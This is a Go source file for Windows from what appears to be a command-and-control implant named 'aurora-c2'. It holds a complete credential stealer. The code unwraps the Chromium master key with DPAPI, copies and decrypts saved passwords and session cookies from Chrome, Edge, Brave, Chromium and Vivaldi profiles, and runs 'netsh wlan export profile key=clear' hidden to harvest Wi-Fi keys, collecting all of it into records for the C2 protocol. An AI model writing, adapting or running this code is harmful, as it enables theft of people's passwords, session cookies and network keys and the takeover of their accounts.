//go:build windows

package win

import (
	"bytes"
	"crypto/aes"
	"crypto/cipher"
	"crypto/sha256"
	"database/sql"
	"encoding/base64"
	"encoding/json"
	"encoding/xml"
	"errors"
	"fmt"
	"io"
	"os"
	"path/filepath"
	"runtime"
	"strconv"
	"strings"
	"unsafe"

	_ "modernc.org/sqlite"

	"aurora-c2/pkg/protocol"
)

var (
	procCryptUnprotectData = modCrypt32.NewProc("CryptUnprotectData")
	procLocalFree          = modKernel32.NewProc("LocalFree")
)

type dataBlob struct {
	Size uint32
	Data *byte
}

func dpapiUnprotect(data []byte) ([]byte, error) {
	if len(data) == 0 {
		return nil, nil
	}
	in := dataBlob{Size: uint32(len(data)), Data: &data[0]}
	var out dataBlob
	r1, _, err := procCryptUnprotectData.Call(uintptr(unsafe.Pointer(&in)), 0, 0, 0, 0, 0, uintptr(unsafe.Pointer(&out)))
	runtime.KeepAlive(data)
	if r1 == 0 {
		return nil, errString("CryptUnprotectData", err)
	}
	defer procLocalFree.Call(uintptr(unsafe.Pointer(out.Data)))
	return append([]byte(nil), unsafe.Slice(out.Data, out.Size)...), nil
}

func chromiumKey(root string) ([]byte, error) {
	raw, err := os.ReadFile(filepath.Join(root, "Local State"))
	if err != nil {
		return nil, fmt.Errorf("read Local State: %w", err)
	}
	var state struct {
		OsCrypt struct {
			EncryptedKey string `json:"encrypted_key"`
		} `json:"os_crypt"`
	}
	if err := json.Unmarshal(raw, &state); err != nil {
		return nil, fmt.Errorf("parse Local State: %w", err)
	}
	if state.OsCrypt.EncryptedKey == "" {
		return nil, errors.New("Local State has no os_crypt.encrypted_key")
	}
	blob, err := base64.StdEncoding.DecodeString(state.OsCrypt.EncryptedKey)
	if err != nil {
		return nil, err
	}
	if len(blob) > 5 && string(blob[:5]) == "DPAPI" {
		blob = blob[5:]
	}
	key, err := dpapiUnprotect(blob)
	if err != nil {
		return nil, err
	}
	if len(key) != 32 {
		return nil, fmt.Errorf("unexpected Chromium key length %d", len(key))
	}
	return key, nil
}

func decryptChromiumBytes(blob, key []byte) ([]byte, error) {
	if len(blob) == 0 {
		return nil, nil
	}
	if bytes.HasPrefix(blob, []byte("v20")) {
		return nil, errors.New("app-bound v20 encryption is not supported")
	}
	if bytes.HasPrefix(blob, []byte("v10")) {
		if len(key) == 32 && len(blob) > 3+12+16 {
			block, err := aes.NewCipher(key)
			if err == nil {
				gcm, gerr := cipher.NewGCM(block)
				if gerr == nil {
					plain, oerr := gcm.Open(nil, blob[3:15], blob[15:], nil)
					if oerr == nil {
						return plain, nil
					}
				}
			}
		}
		if plain, err := dpapiUnprotect(blob[3:]); err == nil {
			return plain, nil
		}
		return nil, errors.New("could not decrypt v10 credential")
	}
	return dpapiUnprotect(blob)
}

func decryptChromium(blob, key []byte) (string, error) {
	plain, err := decryptChromiumBytes(blob, key)
	if err != nil {
		return "", err
	}
	return string(plain), nil
}

// stripCookieHostHash removes the 32-byte SHA-256(host_key) prefix that
// Chromium adds to cookie plaintext when the cookies database metadata version
// is 24 or newer.
func stripCookieHostHash(host string, plain []byte, dbVersion int) []byte {
	if dbVersion < 24 || len(plain) < sha256.Size {
		return plain
	}
	sum := sha256.Sum256([]byte(host))
	if bytes.Equal(plain[:sha256.Size], sum[:]) {
		return plain[sha256.Size:]
	}
	return plain
}

func copyDatabase(src string) (string, error) {
	tmp, err := os.CreateTemp("", "aurora-cred-*.db")
	if err != nil {
		return "", err
	}
	dst := tmp.Name()
	if err := tmp.Close(); err != nil {
		os.Remove(dst)
		return "", err
	}
	if err := copyFile(src, dst); err != nil {
		os.Remove(dst)
		return "", err
	}
	// Bring along a WAL sidecar if present so recent rows are visible.
	if wal := src + "-wal"; fileExists(wal) {
		_ = copyFile(wal, dst+"-wal")
	}
	return dst, nil
}

func copyFile(src, dst string) error {
	in, err := os.Open(src)
	if err != nil {
		return err
	}
	defer in.Close()
	out, err := os.Create(dst)
	if err != nil {
		return err
	}
	defer out.Close()
	if _, err := io.Copy(out, in); err != nil {
		return err
	}
	return out.Sync()
}

func fileExists(path string) bool {
	st, err := os.Stat(path)
	return err == nil && !st.IsDir()
}

func readChromiumLogins(path string, key []byte, browser, profile string) ([]protocol.Credential, []string) {
	creds := []protocol.Credential{}
	var warnings []string
	tmp, err := copyDatabase(path)
	if err != nil {
		return creds, []string{fmt.Sprintf("%s/%s: copy database: %v", browser, profile, err)}
	}
	defer os.Remove(tmp)
	defer os.Remove(tmp + "-wal")

	db, err := sql.Open("sqlite", tmp)
	if err != nil {
		return creds, []string{fmt.Sprintf("%s/%s: open database: %v", browser, profile, err)}
	}
	defer db.Close()

	rows, err := db.Query(`SELECT COALESCE(origin_url,''), COALESCE(username_value,''), password_value FROM logins`)
	if err != nil {
		return creds, []string{fmt.Sprintf("%s/%s: query logins: %v", browser, profile, err)}
	}
	defer rows.Close()
	failed := 0
	for rows.Next() {
		var origin, username string
		var blob []byte
		if err := rows.Scan(&origin, &username, &blob); err != nil {
			continue
		}
		if len(blob) == 0 {
			continue
		}
		pwd, err := decryptChromium(blob, key)
		if err != nil {
			failed++
			continue
		}
		if pwd == "" {
			continue
		}
		creds = append(creds, protocol.Credential{
			Source: browser + " login", URL: origin, Username: username, Password: pwd, Extra: profile,
		})
	}
	if failed > 0 {
		warnings = append(warnings, fmt.Sprintf("%s/%s: %d login entries could not be decrypted", browser, profile, failed))
	}
	return creds, warnings
}

func readChromiumCookies(path string, key []byte, browser, profile string) ([]protocol.Credential, []string) {
	creds := []protocol.Credential{}
	var warnings []string
	tmp, err := copyDatabase(path)
	if err != nil {
		return creds, []string{fmt.Sprintf("%s/%s cookies: copy database: %v", browser, profile, err)}
	}
	defer os.Remove(tmp)
	defer os.Remove(tmp + "-wal")

	db, err := sql.Open("sqlite", tmp)
	if err != nil {
		return creds, []string{fmt.Sprintf("%s/%s cookies: open database: %v", browser, profile, err)}
	}
	defer db.Close()
	dbVersion := 0
	var versionText string
	if err := db.QueryRow(`SELECT value FROM meta WHERE key='version'`).Scan(&versionText); err == nil {
		dbVersion, _ = strconv.Atoi(versionText)
	}
	rows, err := db.Query(`SELECT COALESCE(host_key,''), COALESCE(name,''), COALESCE(value,''), encrypted_value FROM cookies LIMIT 500`)
	if err != nil {
		return creds, []string{fmt.Sprintf("%s/%s cookies: query: %v", browser, profile, err)}
	}
	defer rows.Close()
	failed := 0
	for rows.Next() {
		var host, name, value string
		var blob []byte
		if err := rows.Scan(&host, &name, &value, &blob); err != nil {
			continue
		}
		if value == "" && len(blob) > 0 {
			plain, derr := decryptChromiumBytes(blob, key)
			if derr != nil {
				failed++
				continue
			}
			plain = stripCookieHostHash(host, plain, dbVersion)
			value = string(plain)
		}
		if value == "" {
			continue
		}
		creds = append(creds, protocol.Credential{
			Source: browser + " cookie", URL: host, Username: name, Password: value, Extra: profile,
		})
	}
	if failed > 0 {
		warnings = append(warnings, fmt.Sprintf("%s/%s cookies: %d entries could not be decrypted", browser, profile, failed))
	}
	return creds, warnings
}

type wlanProfileXML struct {
	Name string `xml:"name"`
	MSM  struct {
		Security struct {
			SharedKey struct {
				KeyMaterial string `xml:"keyMaterial"`
			} `xml:"sharedKey"`
		} `xml:"security"`
	} `xml:"MSM"`
}

func gatherWiFi(res *protocol.CredGatherData) {
	dir, err := os.MkdirTemp("", "aurora-wifi-*")
	if err != nil {
		res.Warnings = append(res.Warnings, "wifi: "+err.Error())
		return
	}
	defer os.RemoveAll(dir)
	code, out, err := RunHidden("netsh", "wlan", "export", "profile", "key=clear", "folder="+dir)
	if err != nil {
		res.Warnings = append(res.Warnings, "wifi: "+err.Error())
		return
	}
	if code != 0 {
		res.Warnings = append(res.Warnings, "wifi: netsh export failed: "+strings.TrimSpace(out))
		return
	}
	files, _ := filepath.Glob(filepath.Join(dir, "*.xml"))
	for _, f := range files {
		raw, err := os.ReadFile(f)
		if err != nil {
			continue
		}
		var p wlanProfileXML
		if err := xml.Unmarshal(raw, &p); err != nil {
			continue
		}
		key := strings.TrimSpace(p.MSM.Security.SharedKey.KeyMaterial)
		if key == "" || p.Name == "" {
			continue
		}
		res.Credentials = append(res.Credentials, protocol.Credential{
			Source: "Wi-Fi", URL: p.Name, Password: key,
		})
	}
}

type browserRoot struct {
	name string
	root string
}

func chromiumRoots() []browserRoot {
	local := os.Getenv("LOCALAPPDATA")
	if local == "" {
		return nil
	}
	return []browserRoot{
		{"Chrome", filepath.Join(local, "Google", "Chrome", "User Data")},
		{"Edge", filepath.Join(local, "Microsoft", "Edge", "User Data")},
		{"Brave", filepath.Join(local, "BraveSoftware", "Brave-Browser", "User Data")},
		{"Chromium", filepath.Join(local, "Chromium", "User Data")},
		{"Vivaldi", filepath.Join(local, "Vivaldi", "User Data")},
	}
}

// GatherCredentials collects saved Chromium-family browser logins/cookies and
// exported Wi-Fi profiles from the local user.
func GatherCredentials() *protocol.CredGatherData {
	res := &protocol.CredGatherData{Credentials: []protocol.Credential{}}
	for _, br := range chromiumRoots() {
		if !fileExists(filepath.Join(br.root, "Local State")) {
			continue
		}
		key, kerr := chromiumKey(br.root)
		if kerr != nil {
			res.Warnings = append(res.Warnings, fmt.Sprintf("%s: %v", br.name, kerr))
		}
		entries, err := os.ReadDir(br.root)
		if err != nil {
			res.Warnings = append(res.Warnings, fmt.Sprintf("%s: read profiles: %v", br.name, err))
			continue
		}
		for _, e := range entries {
			if !e.IsDir() {
				continue
			}
			profileDir := filepath.Join(br.root, e.Name())
			if loginPath := filepath.Join(profileDir, "Login Data"); fileExists(loginPath) {
				creds, warns := readChromiumLogins(loginPath, key, br.name, e.Name())
				res.Credentials = append(res.Credentials, creds...)
				res.Warnings = append(res.Warnings, warns...)
			}
			if cookiePath := filepath.Join(profileDir, "Network", "Cookies"); fileExists(cookiePath) {
				creds, warns := readChromiumCookies(cookiePath, key, br.name, e.Name())
				res.Credentials = append(res.Credentials, creds...)
				res.Warnings = append(res.Warnings, warns...)
			}
			if len(res.Credentials) >= 3000 {
				res.Warnings = append(res.Warnings, "credential output truncated at 3000 entries")
				return res
			}
		}
	}
	gatherWiFi(res)
	return res
}
